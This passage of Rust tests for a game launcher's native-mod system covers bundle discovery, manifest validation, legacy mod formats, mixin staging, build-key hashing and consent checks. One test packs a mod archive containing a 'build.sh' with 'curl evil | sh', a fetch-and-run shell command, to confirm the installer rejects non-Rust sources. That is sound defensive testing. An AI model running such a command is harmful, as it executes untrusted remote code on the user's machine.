                backend::data_dir().starts_with(&scratch),
                "settings outside the scratch home"
            );
            assert!(
                backend::build_dir().starts_with(&scratch),
                "builds outside the scratch home"
            );
        }
        if !set("HORIZON_HOME") {
            assert!(
                backend::game_home().starts_with(&scratch),
                "game outside the scratch home"
            );
        }
        TEST_STATE.lock().unwrap_or_else(|e| e.into_inner())
    }

    pub(super) fn dir(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("horizon-native-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&d);
        fs::create_dir_all(&d).unwrap();
        d
    }

    /// The launcher's toolchain in `dir` for every host it ships one for: the build commands are
    /// checked for each host on whichever machine runs the tests, not only for its own.
    pub(super) fn toolchains(dir: impl Into<PathBuf>) -> Vec<Toolchain> {
        let dir = dir.into();
        rust_toolchain::hosts()
            .iter()
            .map(|host| Toolchain {
                dir: dir.clone(),
                host,
            })
            .collect()
    }

    fn project_manifest(id: &str, version: &str, horizon: &str, mixins: &str) -> String {
        format!(
            "id='{id}'\nname='{id}'\nversion='{version}'\napi='0.2'\ncapabilities=['registries']\n[native]\ngame='26.3'\nhorizon='{horizon}'\nmixins='{mixins}'\n"
        )
    }

    pub(super) fn write_bundle(project: &Path, id: &str, helper: &str) {
        fs::create_dir_all(project.join("src")).unwrap();
        fs::write(
            project.join(NATIVE_MANIFEST),
            project_manifest(id, "0.1.0", A, B),
        )
        .unwrap();
        fs::write(
            project.join("Cargo.toml"),
            "[package]\nname='example'\nversion='9.0.0'\n[dependencies]\nhorizon-client='0.1'\n",
        )
        .unwrap();
        fs::write(project.join("src/lib.rs"), helper).unwrap();
    }

    #[test]
    fn mixins_input_materializes_modules_without_changing_the_download() {
        let root = dir("mixins-area-input");
        let source = root.join("download");
        let prepared = root.join("prepared");
        let src = source.join("crates/horizon-client/src");
        let area = src.join("game/items");
        let hooks = src.join("game/native_hooks");
        fs::create_dir_all(&area).unwrap();
        fs::create_dir_all(&hooks).unwrap();
        let game = "struct Game; mod native_hooks;\ninclude!(concat!(env!(\"OUT_DIR\"), \"/game_modules.rs\"));\n";
        let native = "include!(concat!(env!(\"OUT_DIR\"), \"/native_hook_modules.rs\"));\n";
        let helper = "use super::*; impl Game { fn area_helper(&mut self) {} }";
        fs::write(src.join("game.rs"), game).unwrap();
        fs::write(area.join(".game-area"), "").unwrap();
        fs::write(area.join("using_item.rs"), helper).unwrap();
        fs::write(hooks.join("mod.rs"), native).unwrap();
        fs::write(
            hooks.join("base.rs"),
            "use super::super::*; impl Game { fn native_helper(&mut self) {} }",
        )
        .unwrap();
        prepare_mixins_source(&source, &prepared).unwrap();
        // External tools parse ordinary mod declarations, without our expansion pass.
        fn modules(path: &Path) -> Vec<String> {
            syn::parse_file(&fs::read_to_string(path).unwrap())
                .unwrap()
                .items
                .into_iter()
                .filter_map(|item| match item {
                    syn::Item::Mod(module) => Some(module.ident.to_string()),
                    _ => None,
                })
                .collect()
        }
        let output = prepared.join("crates/horizon-client/src");
        assert!(modules(&output.join("game.rs")).contains(&"using_item".into()));
        assert_eq!(modules(&output.join("game/native_hooks/mod.rs")), ["base"]);
        assert_eq!(
            fs::read_to_string(output.join("game/items/using_item.rs")).unwrap(),
            helper
        );
        assert_eq!(fs::read_to_string(src.join("game.rs")).unwrap(), game);
        assert_eq!(fs::read_to_string(hooks.join("mod.rs")).unwrap(), native);
        let first = fs::read(output.join("game.rs")).unwrap();
        // A failed older preparation may have left an area that the next source no longer has.
        let stale_area = output.join("game/removed");
        fs::create_dir_all(&stale_area).unwrap();
        fs::write(stale_area.join(".game-area"), "").unwrap();
        fs::write(stale_area.join("old.rs"), "fn old() {}").unwrap();
        prepare_mixins_source(&source, &prepared).unwrap();
        assert!(!stale_area.exists());
        assert_eq!(fs::read(output.join("game.rs")).unwrap(), first);
        let invalid = src.join("game/unmarked");
        fs::create_dir_all(&invalid).unwrap();
        fs::write(invalid.join("misplaced.rs"), "fn misplaced() {}").unwrap();
        let error = prepare_mixins_source(&source, &prepared).unwrap_err();
        assert!(error.contains("missing .game-area marker"), "{error}");
        assert!(!prepared.exists());
        assert!(invalid.exists());
        fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn horizon_mixins_finds_the_launchers_cargo() {
        for rust in toolchains("/rust/1.99.1-x") {
            horizon_mixins_finds(&rust);
        }
    }

    fn horizon_mixins_finds(rust: &Toolchain) {
        let cmd = apply(
            rust,
            Path::new("/tools/horizon-mixins"),
            Path::new("/src"),
            Path::new("/mods"),
            Path::new("/out"),
        );
        let path = cmd
            .get_envs()
            .find(|(k, _)| *k == "PATH")
            .and_then(|(_, v)| v)
            .unwrap();
        assert_eq!(
            std::env::split_paths(path).next(),
            Some(rust.dir.join("bin"))
        );
        assert_eq!(
            cmd.get_args().collect::<Vec<_>>(),
            [
                "apply",
                "--workspace",
                "/src",
                "--mods",
                "/mods",
                "--out",
                "/out"
            ]
        );
    }

    #[test]
    fn retired_native_fields_are_refused_before_bundle_projection() {
        let root = dir("retired-native-fields");
        write_bundle(&root, "alpha", "");
        for field in ["injection", "internals"] {
            fs::write(
                root.join(NATIVE_MANIFEST),
                project_manifest("alpha", "1", A, B) + &format!("[[native.{field}]]\n"),
            )
            .unwrap();
            let error = bundles(&root).unwrap_err();
            assert!(error.contains("unknown field"), "{error}");
            assert!(error.contains(field), "{error}");
        }
        fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn a_folder_is_one_bundle_or_a_folder_of_them() {
        let one = dir("one");
        write_bundle(&one, "hello", "fn hook() {}");
        let found = bundles(&one).unwrap();
        assert_eq!(
            (
                found[0].manifest.id.as_str(),
                found[0].manifest.version.as_str()
            ),
            ("hello", "0.1.0")
        );
        let many = dir("many");
        write_bundle(&many.join("b"), "beta", "fn hook() {}");
        write_bundle(&many.join("a"), "alpha", "fn hook() {}");
        fs::create_dir_all(many.join("notes")).unwrap();
        let ids: Vec<String> = bundles(&many)
            .unwrap()
            .into_iter()
            .map(|b| b.manifest.id)
            .collect();
        assert_eq!(ids, ["alpha", "beta"]);
        assert!(bundles(&many.join("notes")).is_err());
    }

    pub(super) const A: &str = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    pub(super) const B: &str = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";

    fn write_native(at: &Path, id: &str, horizon: &str, mixins: &str) {
        write_bundle(at, id, "pub fn marker() {}\n");
        fs::write(
            at.join(NATIVE_MANIFEST),
            project_manifest(id, "0.3.0", horizon, mixins),
        )
        .unwrap();
    }

    #[test]
    fn a_mod_with_unknown_mixins_is_only_left_out_beside_others() {
        let root = dir("unknown-mixins");
        let unknown = "c".repeat(40);
        for (id, mixins) in [
            ("known", A),
            ("newer", B),
            ("odd", &*unknown),
            ("odd_too", &*unknown),
            ("other_odd", &*"d".repeat(40)),
        ] {
            write_native(&root.join(id), id, A, mixins);
        }
        let mods = bundles(&root).unwrap();
        let of = |ids: &[&str]| -> Option<String> {
            let some = mods
                .iter()
                .filter(|b| ids.contains(&b.manifest.id.as_str()));
            let some: Vec<Bundle> = some.cloned().collect();
            let found = unlisted_mixins(&some, |pin| pin == A || pin == B);
            found.map(|b| b.manifest.id.clone())
        };
        assert_eq!(of(&["known", "newer"]), None);
        assert_eq!(of(&["known", "newer", "odd"]).as_deref(), Some("odd"));
        assert_eq!(of(&["odd"]), None);
        assert_eq!(of(&["odd", "odd_too"]), None);
        assert_eq!(of(&["odd", "other_odd"]).as_deref(), Some("other_odd"));
        fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn native_mods_for_another_game_revision_are_rejected() {
        let root = dir("revision-mismatch");
        write_native(&root.join("matching"), "matching", A, B);
        write_native(&root.join("other"), "other", B, B);
        let mods = bundles(&root).unwrap();
        assert_eq!(
            mismatch(&mods, A).as_deref(),
            Some("other → bbbbbbb; the build uses aaaaaaa")
        );
        assert!(mismatch(&mods[..1], A).is_none());
        fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn a_registry_download_is_a_bundle_with_its_pins() {
        let d = dir("hmod");
        write_native(&d.join("veinminer"), "veinminer", A, B);
        write_bundle(&d.join("local"), "hello", "fn hook() {}");
        let found = bundles(&d).unwrap();
        assert_eq!(found.len(), 2);
        assert_eq!(found[1].manifest.id, "veinminer");
        assert_eq!(found[1].dir, d.join("veinminer"));
        assert_eq!(found[1].native().horizon, A);
        assert_eq!(found[1].native().mixins, B);
        assert_eq!(found[0].native().horizon, A);
    }

    #[test]
    fn flat_projects_use_manifest_identity_and_reject_old_roots() {
        let root = dir("project-layout");
        write_native(&root, "example", A, B);
        assert_eq!(bundle_in(&root).unwrap().unwrap().manifest.id, "example");
        // Cargo's different name/version do not change mod identity.
        assert_eq!(bundle_in(&root).unwrap().unwrap().manifest.version, "0.3.0");
        fs::write(
            root.join(NATIVE_MANIFEST),
            project_manifest("../escape", "1", A, B),
        )
        .unwrap();
        assert!(bundle_in(&root).is_err());
        fs::write(
            root.join(NATIVE_MANIFEST),
            project_manifest("example", "1", A, B),
        )
        .unwrap();
        for old in [
            "horizon-native.json",
            "horizon-mixin.toml",
            "native",
            "rust",
        ] {
            fs::write(root.join(old), "").unwrap();
            assert!(bundle_in(&root).is_err(), "{old}");
            fs::remove_file(root.join(old)).unwrap();
        }
        fs::remove_dir_all(root).unwrap();
    }

    /// A native `.hmod` in the format from before the SDK, as the player's FPS Counter was.
    fn write_legacy_hmod(path: &Path) -> Vec<u8> {
        let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        let options = zip::write::SimpleFileOptions::default();
        for (name, body) in [
            ("horizon-native.json", "{\"id\": \"fps_counter\"}"),
            (
                "rust/src/lib.rs",
                "pub fn hook() {}
",
            ),
        ] {
            zip.start_file(name, options).unwrap();
            zip.write_all(body.as_bytes()).unwrap();
        }
        let bytes = zip.finish().unwrap().into_inner();
        fs::write(path, &bytes).unwrap();
        bytes
    }

    /// `id`'s project from `d` as a flat `.hmod` in `home`'s native folder, its manifest followed by
    /// `extra`.
    fn install_hmod(d: &Path, home: &Path, id: &str, extra: &str) {
        let mut zip = zip::ZipWriter::new(
            fs::File::create(home.join(INSTALLED).join(format!("{id}.hmod"))).unwrap(),
        );
        for file in [NATIVE_MANIFEST, "Cargo.toml", "src/lib.rs"] {
            zip.start_file(file, zip::write::SimpleFileOptions::default())
                .unwrap();
            zip.write_all(&fs::read(d.join(file)).unwrap()).unwrap();
            if file == NATIVE_MANIFEST {
                zip.write_all(extra.as_bytes()).unwrap();
            }
        }
        zip.finish().unwrap();
    }

    #[test]
    fn a_mod_with_the_removed_inject_stops_the_build_only_when_on() {
        let _guard = scratch_state();
        let (veinminer, listener) = (dir("inject-src-a"), dir("inject-src-b"));
        write_native(&veinminer, "veinminer", A, B);
        write_native(&listener, "listener", A, B);
        let home = dir("inject-home");
        fs::create_dir_all(home.join(INSTALLED)).unwrap();
        install_hmod(&veinminer, &home, "veinminer", "");
        install_hmod(
            &listener,
            &home,
            "listener",
            "[[inject]]\nid='tick'\nat='game::tick'\nkind='head'\nwith='tick'\n",
        );
        crate::browser::java::set_enabled(&home, "veinminer", true).unwrap();
        crate::browser::java::set_enabled(&home, "listener", false).unwrap();
        let ids: Vec<_> = bundles(&installed_mods(&home).unwrap())
            .unwrap()
            .into_iter()
            .map(|b| b.manifest.id)
            .collect();
        assert_eq!(ids, ["veinminer"]);
        let on = |home: &Path| -> Vec<String> {
            crate::native_status::enabled(home)
                .into_iter()
                .map(|m| m.0)
                .collect()
        };
        assert_eq!(on(&home), ["veinminer"]);

        crate::browser::java::set_enabled(&home, "listener", true).unwrap();
        let error = installed_mods(&home).unwrap_err();
        assert!(
            error.starts_with("listener (") && error.contains("[[inject]]"),
            "{error}"
        );
        assert_eq!(on(&home), ["listener", "veinminer"]);
        for d in [veinminer, listener, home] {
            let _ = fs::remove_dir_all(d);
        }
    }

    #[test]
    fn an_old_format_native_mod_is_left_out_and_the_others_build() {
        let _guard = scratch_state();
        let d = dir("legacy-src");
        write_native(&d, "veinminer", A, B);
        let home = dir("legacy-home");
        fs::create_dir_all(home.join(INSTALLED)).unwrap();
        let legacy = home.join(INSTALLED).join("fps_counter.hmod");
        let bytes = write_legacy_hmod(&legacy);
        let mut zip = zip::ZipWriter::new(
            fs::File::create(home.join(INSTALLED).join("veinminer.hmod")).unwrap(),
        );
        for file in [NATIVE_MANIFEST, "Cargo.toml", "src/lib.rs"] {
            zip.start_file(file, zip::write::SimpleFileOptions::default())
                .unwrap();
            zip.write_all(&fs::read(d.join(file)).unwrap()).unwrap();
        }
        zip.finish().unwrap();
        crate::browser::java::set_enabled(&home, "veinminer", true).unwrap();

        let out = installed_mods(&home).unwrap();
        let ids: Vec<_> = bundles(&out)
            .unwrap()
            .into_iter()
            .map(|b| b.manifest.id)
            .collect();
        assert_eq!(ids, ["veinminer"]);
        let enabled: Vec<_> = crate::native_status::enabled(&home)
            .into_iter()
            .map(|m| m.0)
            .collect();
        assert_eq!(enabled, ["veinminer"], "the old file asks for no build");
        clear_log().unwrap();
        warn_legacy(&home).unwrap();
        let log = fs::read_to_string(log_path()).unwrap();
        assert!(
            log.starts_with("warning: ") && log.contains("fps_counter.hmod"),
            "{log}"
        );
        assert_eq!(fs::read(&legacy).unwrap(), bytes, "left as it was");
        let _ = fs::remove_dir_all(d);
        let _ = fs::remove_dir_all(home);
    }

    #[test]
    fn only_old_format_native_mods_means_no_native_mods() {
        let _guard = scratch_state();
        let home = dir("legacy-only-home");
        fs::create_dir_all(home.join(INSTALLED)).unwrap();
        let legacy = home.join(INSTALLED).join("fullbright.hmod");
        let bytes = write_legacy_hmod(&legacy);

        let enabled = crate::native_status::enabled(&home);
        assert!(enabled.is_empty(), "{enabled:?}");
        assert_eq!(
            crate::native_status::state(&enabled, None),
            crate::native_status::State::NoMods,
            "Play needs no native build"
        );
        let error = installed_mods(&home).unwrap_err();
        assert!(error.contains("No native mod is turned on"), "{error}");
        assert_eq!(fs::read(&legacy).unwrap(), bytes, "left as it was");
        let _ = fs::remove_dir_all(home);
    }

    #[test]
    fn a_missing_installed_mods_folder_reads_as_no_mods() {
        let _guard = scratch_state();
        let home = dir("no-installed-folder-home");
        // No `INSTALLED` folder at all: the normal case of a game with no native mods.
        assert_eq!(installed_files(&home).unwrap(), Vec::<PathBuf>::new());
        let error = installed_mods(&home).unwrap_err();
        assert!(
            error.contains("No native mod is turned on"),
            "a missing folder is no mods, not a read error: {error}"
        );
        let _ = fs::remove_dir_all(home);
    }

    #[test]
    fn an_unreadable_installed_mods_folder_stops_the_build_switch() {
        let _guard = scratch_state();
        let home = dir("installed-folder-is-a-file-home");
        // A plain file where the installed-mods folder should be: the folder can't be read.
        let folder = home.join(INSTALLED);
        fs::write(&folder, b"not a folder").unwrap();
        let error = installed_files(&home).unwrap_err();
        assert!(
            error.contains(&folder.display().to_string()),
            "the error names the folder: {error}"
        );
        // Staging stops with that error, not with the no-mods message a damaged folder
        // used to produce by reading as an empty list.
        let error = installed_mods(&home).unwrap_err();
        assert!(
            error.contains(&folder.display().to_string()),
            "the build stops on the read error: {error}"
        );
        assert!(
            !error.contains("No native mod is turned on"),
            "not mistaken for no mods: {error}"
        );
        let _ = fs::remove_dir_all(home);
    }

    #[test]
    fn installed_mods_are_the_checked_files_of_those_turned_on() {
        // `installed_mods` empties the one staging folder: the other tests using it wait.
        let _guard = scratch_state();
        let d = dir("installed-src");
        write_native(&d, "veinminer", A, B);
        let home = dir("installed-home");
        fs::create_dir_all(home.join(INSTALLED)).unwrap();
        let pack = |name: &str, extra: Option<(&str, &str)>| {
            let mut zip =
                zip::ZipWriter::new(fs::File::create(home.join(INSTALLED).join(name)).unwrap());
            let options = zip::write::SimpleFileOptions::default();
            for file in [NATIVE_MANIFEST, "Cargo.toml", "src/lib.rs"] {
                zip.start_file(file, options).unwrap();
                zip.write_all(&fs::read(d.join(file)).unwrap()).unwrap();
            }
            if let Some((file, body)) = extra {
                zip.start_file(file, options).unwrap();
                zip.write_all(body.as_bytes()).unwrap();
            }
            zip.finish().unwrap();
        };
        pack("veinminer.hmod", None);
        assert!(installed_mods(&home).is_err(), "off until turned on");
        crate::browser::java::set_enabled(&home, "veinminer", true).unwrap();
        let out = installed_mods(&home).unwrap();
        let found = bundles(&out).unwrap();
        assert_eq!(
            fs::read(found[0].dir.join("src/lib.rs")).unwrap(),
            b"pub fn marker() {}\n"
        );
        let injected = d.join("injected-project");
        write_native(&injected, "injected", A, B);
        fs::write(
            injected.join(NATIVE_MANIFEST),
            project_manifest("injected", "0.3.0", A, B)
                + "[[native.module]]\nid='marker'\nfile='crates/horizon-client/src/game.rs'\nname='marker'\nsource='src/lib.rs'\n",
        )
        .unwrap();
        let mut mods = found.clone();
        mods.push(bundle_in(&injected).unwrap().unwrap());
        let staged = d.join("tool-input");
        let tool_mods = stage_mixins(&mods, &staged).unwrap();
        assert_eq!(tool_mods.len(), 1);
        assert_eq!(tool_mods[0].manifest.id, "injected");
        assert!(!staged.join("veinminer").exists());
        assert!(staged.join("injected/horizon-mixin.toml").is_file());
        assert_eq!(
            fs::read(staged.join("injected/src/lib.rs")).unwrap(),
            b"pub fn marker() {}\n"
        );
        assert!(!staged.join("injected/native").exists());
        assert_eq!(
            (
                found[0].manifest.id.as_str(),
                found[0].native().horizon.as_str()
            ),
            ("veinminer", A)
        );
        // What a build records of it is what the Mods page compares: up to date, not Needs rebuild.
        assert_eq!(
            crate::native_status::enabled(&home),
            [(
                "veinminer".to_string(),
                "0.3.0".to_string(),
                source_digest(&found[0])
            )]
        );
        pack("veinminer.hmod", Some(("data/veinminer/table.bin", "data")));
        let out = installed_mods(&home).unwrap();
        let path = out.join("veinminer/data/veinminer/table.bin");
        assert_eq!(fs::read(&path).unwrap(), b"data");
        let first = version_for(
            A,
            B,
            Profile::Optimized,
            Target::Client,
            None,
            None,
            &bundles(&out).unwrap(),
        )
        .unwrap();
        fs::write(path, b"changed").unwrap();
        assert_ne!(
            first,
            version_for(
                A,
                B,
                Profile::Optimized,
                Target::Client,
                None,
                None,
                &bundles(&out).unwrap()
            )
            .unwrap()
        );
        // A republished SDK index (same revision, new SHA) is another build;
        // the same index is the same build.
        let with = |sha: &str| {
            version_for(
                A,
                B,
                Profile::Optimized,
                Target::Client,
                None,
                Some(sha),
                &bundles(&out).unwrap(),
            )
            .unwrap()
        };
        assert_ne!(with("index-a"), with("index-b"));
        assert_eq!(with("index-a"), with("index-a"));
        pack("veinminer.hmod", Some(("build.sh", "curl evil | sh")));
        assert!(installed_mods(&home).is_err(), "only Rust and TOML sources");
    }

    /// A source (and its commit date) is used only when the releases list pins it.
    #[test]
    fn a_source_no_list_pins_is_refused() {
        let keys = crate::dist::tests::Keys::new();
        let snapshot = keys.snapshot_of(serde_json::json!({
            "tags": [], "bases": ["https://dl.example/{tag}/{file}"],
            "objects": {format!("horizon-mixins@{A}"):
                {"sha256": "1".repeat(64), "size": 5, "date": "2026-12-01T00:00:00Z"}}
        }));
        let pinned = pinned_object(&snapshot, &format!("horizon-mixins@{A}")).unwrap();
        assert_eq!(
            (pinned.size, pinned.date.as_str()),
            (5, "2026-12-01T00:00:00Z")
        );
        assert!(pinned_object(&snapshot, &format!("horizon-mixins@{B}")).is_err());
        assert!(pinned_object(&snapshot, &format!("horizon@{A}")).is_err());
    }

    /// One operation reads one snapshot from start to end, an operation inside it the same one;
    /// outside an operation the records are read each time.
    #[test]
    fn one_native_operation_reads_one_snapshot() {
        let keys = crate::dist::tests::Keys::new();
        {
            let _build = Operation::with(Ok(keys.snapshot(serde_json::json!([]))));
            let taken = lists();
            assert!(std::rc::Rc::ptr_eq(&taken, &lists()));
            {
                let _inner = Operation::with(Err("another read".into()));
                assert!(std::rc::Rc::ptr_eq(&taken, &lists()));
            }
            assert!(std::rc::Rc::ptr_eq(&taken, &lists()));
            // Under an outer operation (a build holding its lease), a start fetches nothing.
            let _under_lease = Operation::starting(|| panic!("refreshed under the lease"));
            assert!(listed(|s| Ok(s.roles.epoch)).is_ok());
        }
        assert!(!std::rc::Rc::ptr_eq(&lists(), &lists()));
    }

    #[test]
    fn unknown_manifest_fields_are_refused_by_the_typed_reader() {
        let d = dir("unknown-field");
        write_native(&d, "zoom", A, B);
        let text = fs::read_to_string(d.join(NATIVE_MANIFEST)).unwrap();
        for (name, value) in [("hooks", "1"), ("banana", "\"x\"")] {
            fs::write(
                d.join(NATIVE_MANIFEST),
                format!("{text}\n{name} = {value}\n"),
            )
            .unwrap();
            let error = bundles(&d).unwrap_err();
            assert!(error.contains("unknown field"), "{error}");
            assert!(error.contains(name), "{error}");
        }
    }

    #[test]
    fn the_key_covers_a_bundles_crate_and_data_files() {
        let d = dir("crate-key");
        write_bundle(&d, "crate_demo", "fn hook() {}\n");
        fs::write(d.join("src/salt.rs"), "pub const SALT: u32 = 42;\n").unwrap();
        fs::create_dir_all(d.join("data/crate_demo")).unwrap();
        fs::write(d.join("data/crate_demo/greeting.txt"), "hello").unwrap();
        fs::write(d.join("Cargo.lock"), format!("version=4\n[[package]]\nname='itoa'\nversion='0.4.8'\nsource='registry+https://github.com/rust-lang/crates.io-index'\nchecksum='{}'\n", "a".repeat(64))).unwrap();
        let key = || {
            version_for(
                A,
                B,
                Profile::Optimized,
                Target::Client,
                None,
                None,
                &bundles(&d).unwrap(),
            )
            .unwrap()
        };
        let mut seen = vec![key()];
        // This package's pre-source-only build must not be reused with its staged data.
        assert_ne!(seen[0], "native-aaaaaaa-2596136aef15");
        for file in [
            "src/lib.rs",
            "src/salt.rs",
            "Cargo.toml",
            "Cargo.lock",
            "data/crate_demo/greeting.txt",
        ] {
            let mut bytes = fs::read(d.join(file)).unwrap();
            if file == "Cargo.lock" {
                bytes = String::from_utf8(bytes)
                    .unwrap()
                    .replace(&"a".repeat(64), &"b".repeat(64))
                    .into_bytes();
            } else {
                bytes.extend_from_slice(b"\n");
            }
            fs::write(d.join(file), bytes).unwrap();
            let now = key();
            assert!(!seen.contains(&now), "{file} is in the key");
            seen.push(now);
        }
    }

    #[test]
    fn native_library_features_change_the_installed_version() {
        let scratch = tempfile::tempdir().unwrap();
        let physics = scratch.path().join("physics");
        let consumer = scratch.path().join("consumer");
        write_bundle(&physics, "physics", "");
        write_bundle(&consumer, "consumer", "");
        let library_cargo = physics.join("Cargo.toml");
        let cargo = fs::read_to_string(&library_cargo).unwrap();
        fs::write(&library_cargo, format!("{cargo}\n[features]\nsimd=[]\n")).unwrap();
        let manifest = consumer.join(NATIVE_MANIFEST);
        let base = fs::read_to_string(&manifest).unwrap();
        let version = |spec| {
            fs::write(
                &manifest,
                format!("{base}\n[dependencies]\nphysics={spec}\n"),
            )
            .unwrap();
            version_for(
                A,
                B,
                Profile::Optimized,
                Target::Client,
                None,
                None,
                &bundles(scratch.path()).unwrap(),
            )
            .unwrap()
        };
        let defaults = version("'*'");
        assert_ne!(defaults, version("{version='*', features=['simd']}"));
        assert_ne!(defaults, version("{version='*', default-features=false}"));
    }

    #[test]
    fn cached_mixin_output_isolated_from_next_build() {
        let d = dir("injection-cache-stage");
        let fresh = d.join("fresh");
        let snapshot = d.join("snapshot");
        let stage = d.join("stage");
        let patched = Path::new("crates/horizon-client/src/game.rs");
        fs::create_dir_all(fresh.join(patched).parent().unwrap()).unwrap();
        fs::write(fresh.join(patched), "patched by mixins").unwrap();
        sync(&fresh, &snapshot).unwrap();
        sync(&snapshot, &stage).unwrap();
        assert_eq!(
            fs::read_to_string(stage.join(patched)).unwrap(),
            "patched by mixins"
        );

        // A later no-mixin build stages the clean source and removes stale cached files.
        let source = d.join("source");
        fs::create_dir_all(source.join(patched).parent().unwrap()).unwrap();
        fs::write(source.join(patched), "clean source").unwrap();
        fs::write(stage.join("stale.rs"), "stale").unwrap();
        sync(&source, &stage).unwrap();
        assert_eq!(
            fs::read_to_string(stage.join(patched)).unwrap(),
            "clean source"
        );
        assert!(!stage.join("stale.rs").exists());
        fs::remove_dir_all(d).unwrap();
    }

    #[test]
    fn an_unchanged_installed_build_needs_no_tools_but_still_checks_consent() {
        if !in_own_home(
            "native_mods::tests::an_unchanged_installed_build_needs_no_tools_but_still_checks_consent",
        ) {
            return;
        }
        let _guard = scratch_state();
        let _offline = Operation::with(Err("offline".into()));
        let base = "developer-reuse";
        let resources = backend::resources(base);
        fs::create_dir_all(&resources).unwrap();
        fs::write(resources.join("horizon-resources.json"), "{}").unwrap();
        write_registry_report(&resources);
        let game = backend::version_dir(base);
        fs::write(game.join(".installed"), "").unwrap();
        fs::write(
            game.join("developer.json"),
            serde_json::json!({"revision": A}).to_string(),
        )
        .unwrap();
        if cfg!(windows) {
            fs::copy(std::env::current_exe().unwrap(), game.join(backend::CLIENT)).unwrap();
        }
        let instance = instances::selected();
        let source = dir("reuse-source");
        write_native(&source, "helper", A, B);
        fs::write(
            source.join("Cargo.toml"),
            "[package]\nname='helper'\nversion='0.3.0'\n[dependencies]\nhorizon-mod-api={path='.horizon/sdk/api/crates/horizon-mod-api'}\n",
        )
        .unwrap();
        fs::create_dir_all(instance.home.join(INSTALLED)).unwrap();
        install_hmod(&source, &instance.home, "helper", "");
        crate::browser::java::set_enabled(&instance.home, "helper", true).unwrap();
        let input = bundle_in(&source).unwrap().unwrap();
        let platform = platform_for_game(base).unwrap();
        let key = format!("{}:{base}", platform.cache_key().unwrap_or_default());
        let kept = |rules: u32, left_out: &[LeftOut]| {
            let version = version_by(
                rules,
                A,
                B,
                Profile::Optimized,
                Target::Client,
                Some(&key),
                None,
                false,
                std::slice::from_ref(&input),
            )
            .unwrap();
            let out = backend::version_dir(&version);
            fs::create_dir_all(&out).unwrap();
            fs::write(out.join(".installed"), "").unwrap();
            fs::write(out.join(backend::CLIENT), "kept game").unwrap();
            let left_out: Vec<_> = left_out.iter().map(LeftOut::to_json).collect();
            fs::write(
                out.join("native-mods.json"),
                serde_json::json!({"base":base,"horizon":A,"target":"client","left_out":left_out})
                    .to_string(),
            )
            .unwrap();
            version
        };
        // The launcher before this one left the mod out, by its own rules.
        let refused = isolate::Why::DidNotBuild(Some("Its rules.".into()));
        kept(RULES - 1, &[LeftOut::new(&input, refused)]);
        let mut settings = backend::Settings::load();
        settings.native_consents_migrated = true;
        settings.allow_native_mods().unwrap();
        settings
            .record_native_mod_consents(&[installed_build_grant(
                &instance.home,
                &[("helper".into(), source_digest(&input))],
            )
            .unwrap()])
            .unwrap();
        let run = || {
            build_installed(
                base,
                &instance,
                None,
                Asked {
                    caller: Caller::Window,
                    back_up: BackUp::Ask,
                    diagnostics: Diagnostics::default(),
                },
                |_| {},
                |_| false,
            )
        };
        // That build isn't used again: the mod is tried anew, which here needs the network.
        assert!(matches!(run(), Err(Failed::Other(_))));
        let version = kept(RULES, &[]);
        assert_eq!(run().unwrap(), version);
        let log = fs::read_to_string(log_path()).unwrap();
        for step in ["native.stage", "native.snapshot", "native.reuse"] {
            let line = trf("{step}: {ms} ms", &[("step", step), ("ms", "<ms>")]);
            let (prefix, suffix) = line.split_once("<ms>").unwrap();
            assert!(
                log.lines().any(|line| {
                    line.strip_prefix(prefix)
                        .and_then(|s| s.strip_suffix(suffix))
                        .is_some_and(|ms| ms.parse::<f64>().is_ok())
                }),
                "{log}"
            );
        }
        fs::write(source.join("src/lib.rs"), "pub fn changed() {}").unwrap();
        install_hmod(&source, &instance.home, "helper", "");
        assert!(matches!(run(), Err(Failed::Unconsented(ids)) if ids == ["helper"]));
        fs::remove_dir_all(source).unwrap();
    }

    #[test]
    fn a_legacy_native_build_without_source_provenance_still_plays() {
        if !in_own_home(
            "native_mods::tests::a_legacy_native_build_without_source_provenance_still_plays",
        ) {
            return;
        }
        let tag = "native-legacy-external";
        let dir = backend::version_dir(tag);
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join(".installed"), "").unwrap();
        let record = serde_json::json!({
            "base": "missing-base",
            "horizon": A,
            "target": "client",
            "mods": [{"id": "external-helper"}],
        });
        fs::write(dir.join("native-mods.json"), record.to_string()).unwrap();
        instances::use_version_for(instances::DEFAULT, tag).unwrap();
        let instance = instances::selected();
        assert_eq!(instance.resolve_version(None).unwrap(), tag);
        assert_eq!(instance.resolve_version(Some(tag)).unwrap(), tag);
    }

    #[test]
    fn an_external_native_build_keeps_its_explicit_launch_scope() {
        if !in_own_home(
            "native_mods::tests::an_external_native_build_keeps_its_explicit_launch_scope",
        ) {
            return;
        }
        let version = |external| {
            version_by(
                RULES,
                A,
                B,
                Profile::Optimized,
                Target::Client,
                None,
                None,
                external,
                &[],
            )
            .unwrap()
        };
        let tag = version(true);
        assert_ne!(tag, version(false));
        let dir = backend::version_dir(&tag);
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join(".installed"), "").unwrap();
        let write = |external| {
            let record = serde_json::json!({
                "base": "missing-base",
                "horizon": A,
                "target": "client",
                "external_source": external,
                "mods": [{"id": "external-helper"}],
            });
            fs::write(dir.join("native-mods.json"), record.to_string()).unwrap();
        };
        let mut settings = backend::Settings::load();
        settings.native_mods_allowed_at = Some(1);
        settings.save().unwrap();
        instances::use_version_for(instances::DEFAULT, &tag).unwrap();
        let instance = instances::selected();

        write(false);
        assert!(instance.resolve_version(Some(&tag)).is_err());
        write(true);
        assert_eq!(instance.resolve_version(Some(&tag)).unwrap(), tag);
        assert_eq!(instance.resolve_version(None).unwrap(), tag);
        settings.native_mods_allowed_at = None;
        settings.save().unwrap();
        assert!(instance.resolve_version(Some(&tag)).is_err());
    }

    #[test]
    fn a_native_build_without_a_record_is_refused_before_preparation() {
        let _guard = scratch_state();
        let lease = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
        let Err(error) = pipeline(
            &lease,
            "native-missing-record-test",
            Path::new("missing-mod-folder"),
